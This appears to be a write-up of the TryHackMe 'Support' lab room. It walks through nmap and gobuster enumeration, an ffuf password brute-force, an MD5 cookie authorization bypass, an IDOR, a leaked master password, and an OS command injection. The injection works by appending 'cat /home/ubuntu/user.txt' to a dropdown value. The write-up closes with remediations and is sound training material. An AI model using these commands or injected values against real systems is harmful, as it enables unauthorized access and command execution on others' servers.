# TryHackMe – Support | VAPT Write-up

## 1. About TryHackMe

TryHackMe is an online cybersecurity training platform offering practical labs in penetration testing, ethical hacking, networking, and defensive security.

### Room Overview
- **Room:** Support
- **Difficulty:** Medium
- **Target IP:** 10.49.166.245
- **OS:** Linux (Ubuntu)
- **Focus:** Web Application Penetration Testing

### Key Concepts
- Network and Directory Enumeration
- Authentication Testing
- Cookie Manipulation
- IDOR
- Information Disclosure
- Command Injection
- Remote Code Execution

---

## 2. Reconnaissance and Enumeration

### 2.1 Network Scanning – Nmap

**Tool:** Nmap

```bash
nmap -sV -sC -p- 10.49.166.245
```

**Findings:**

| Port | Service | Version |
|---|---|---|
| 22 | SSH | OpenSSH 9.6p1 |
| 80 | HTTP | Apache 2.4.58 |

![Nmap Scan Results](Screenshot_22-12-2026_125114_tryhackme.com.jpeg)

**Observations:**
- SSH was accessible on port 22.
- HTTP was accessible on port 80.
- Apache hosted the Support Operations application.
- The PHP session cookie did not have the HttpOnly flag enabled.

### 2.2 Directory Enumeration – Gobuster

**Tool:** Gobuster

```bash
gobuster dir -u http://10.49.166.245 \
-w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt \
-x php,html,txt
```

The scan identified application-related resources and directories.

![Gobuster Enumeration](Screenshot_22-12-2026_12586_tryhackme.com.jpeg)

---

## 3. Exploitation and Attack Methodology

### Step 1: Employee Authentication

The login page disclosed the corporate email address:

```text
help@support.thm
```

![Employee Authentication Page](Screenshot_22-12-2026_13046_tryhackme.com.jpeg)
**Tool:** FFUF

```bash
ffuf -w /usr/share/wordlists/rockyou.txt \
-X POST \
-d "email=help@support.thm&password=FUZZ" \
-H "Content-Type: application/x-www-form-urlencoded" \
-u http://10.49.166.245/ \
-fc 200
```

The password parameter was tested using the RockYou wordlist.

![FFUF Password Testing](Screenshot_22-12-2026_125945_tryhackme.com.jpeg)

### Step 2: Cookie Manipulation – Authorization Bypass

After authentication, browser Developer Tools were inspected to examine the application's stored authorization values.

The application used MD5 hashes to represent authorization status.

The browser's storage was inspected to identify the authorization value.

![Browser Cookie and Storage Inspection](Screenshot_22-12-2026_13146_tryhackme.com.jpeg)

**MD5 of false:**

```text
68934a3e9455fa72420237eb05902327
```

**MD5 of true:**

```text
b326b5062b2f0e69046810717534cb09
```

Verification command:

```bash
echo -n "true" | md5sum
```

The hashes were also examined using an online hash calculator.

![MD5 Hash Testing](Screenshot_22-12-2026_13243_crackstation.net.jpeg)

![MD5 Hash Calculation](Screenshot_22-12-2026_13436_cyberchef.org.jpeg)



After changing the authorization value, the IT Administration Panel became accessible.

![IT Administration Panel](Screenshot_22-12-2026_1311_tryhackme.com.jpeg)

**Vulnerability:** Client-Side Authorization Bypass.

### Step 3: Internal User API Enumeration – IDOR

The application exposed an internal user API.

Initial request:

```http
GET /user/3
```

The response disclosed the authenticated user's information.

![Initial Internal User API Response](Screenshot_22-12-2026_131151_tryhackme.com.jpeg)

The user identifier was modified:

```http
GET /user/1
```

The response revealed:

```json
{
  "email": "specialadmin@support.thm",
  "2FA": false,
  "admin": true
}
```

![IDOR – Administrator Profile Disclosure](Screenshot_22-12-2026_13620_tryhackme.com.jpeg)

**Observations:**
- Another user's profile could be accessed by modifying the user identifier.
- The administrator's email address was disclosed.
- Object-level authorization was insufficient.

**Vulnerability:** Insecure Direct Object Reference (IDOR).

### Step 4: Skin Directory Enumeration

The following directory was accessible:

```text
http://10.49.166.245/skins/
```

The directory listing exposed:

```text
blue.php
default.php
green.php
red.php
```

![Skins Directory Listing](Screenshot_22-12-2026_13742_tryhackme.com.jpeg)

The theme-selection functionality was further investigated to understand how the application handled file access.

### Step 5: Configuration File Disclosure

Inspection of the application source code revealed sensitive configuration information.

```php
<?php

$MASTER_PASSWORD = 'support@123';
$SITE_VER = '1.0';
$SITE_NAME = 'support_portal';

?>
```

![Application Source Code and Master Password](Screenshot_22-12-2026_131233_tryhackme.com.jpeg)

**Findings:**
- A master password was stored in the application configuration.
- Sensitive configuration information was exposed.
- The discovered credential was used for further authentication testing.

**Vulnerability:** Sensitive Information Disclosure.

### Step 6: Administrator Authentication

The administrator email identified through IDOR was:

```text
specialadmin@support.thm
```

The discovered master password was used during further administrator authentication testing.

![Administrator Login](Screenshot_22-12-2026_131252_tryhackme.com.jpeg)

The application subsequently displayed an Administrator Access Confirmed notification.

![Administrator Access Confirmation and Flag](Screenshot_22-12-2026_13134_tryhackme.com.jpeg)

### Step 7: Identifying Command Injection

After obtaining administrator access, the date-selection functionality in the application footer was inspected.

The original date option was:

```html
<option value="date:id" selected>
    Date
</option>
```

![Date Selection Functionality](Screenshot_22-12-2026_131332_tryhackme.com.jpeg)

The application's dropdown HTML was inspected using browser Developer Tools.

![Date Dropdown HTML Inspection](Screenshot_22-12-2026_131912_tryhackme.com.jpeg)

A modified option was tested:

```html
<option value="date +&quot;%H:%M:%S&quot;; cat /home/ubuntu/user.txt">
    Time
</option>
```

![Modified Date Option](Screenshot_22-12-2026_13215_tryhackme.com.jpeg)

Additional date-related input and output were examined.



**Vulnerability:** OS Command Injection.

### Step 8: Command Execution and User Flag Retrieval

The following command was tested through the application's date functionality:

```bash
date +"%H:%M:%S"; cat /home/ubuntu/user.txt
```

The command performs two operations:

1. Displays the current system time.
2. Reads the user flag file.

The user flag was located at:

```text
/home/ubuntu/user.txt
```
![Modified Date Option](image-25.png)

Successful command execution demonstrated that user-controlled input could influence operating system command execution.

---

## 4. Vulnerabilities Identified

| Vulnerability | Security Impact |
|---|---|
| Weak Authentication | Password guessing could compromise accounts. |
| Client-Side Authorization | Manipulation of authorization values enabled restricted access. |
| IDOR | Unauthorized access to other users' information. |
| Information Disclosure | Exposure of sensitive configuration and credentials. |
| Insecure File Access | Application file access restrictions required improvement. |
| OS Command Injection | Operating system command execution. |
| Missing HttpOnly Attribute | Increased session-cookie exposure to client-side scripts. |

---

## 5. Recommended Remediations

1. **Authentication Security:** Implement strong passwords, rate limiting, account lockout, and MFA.
2. **Secure Authorization:** Enforce privilege checks on the server instead of trusting client-side values.
3. **Prevent IDOR:** Validate object ownership and authorization on every API request.
4. **Prevent Information Disclosure:** Restrict configuration file access and securely store application secrets.
5. **Secure File Access:** Disable unnecessary directory listing and implement strict file-access allowlists.
6. **Prevent Command Injection:** Avoid passing user-controlled input to shell execution functions. Prefer native application functions.
7. **Secure Session Management:** Enable HttpOnly, Secure, and appropriate SameSite cookie attributes.

---

## 6. Conclusion

The TryHackMe Support room demonstrated how multiple web application security weaknesses can be chained to compromise an application.

The assessment began with network and directory enumeration using Nmap and Gobuster. Further testing revealed client-side authorization weaknesses and an IDOR vulnerability in the internal user API.

Sensitive configuration information was subsequently discovered, followed by administrator authentication and testing of the date-selection functionality for command injection.

The exercise highlighted the importance of server-side authorization, secure configuration management, API security, and proper input validation.

**Key Takeaway:** Individual vulnerabilities can have a significantly greater impact when chained together, potentially resulting in unauthorized administrative access and remote command execution.

### Tools Used
- Nmap
- Gobuster
- FFUF
- Browser Developer Tools
- MD5 Hash Calculator
- Linux Command Line

*All testing was performed within the authorized TryHackMe lab environment.*
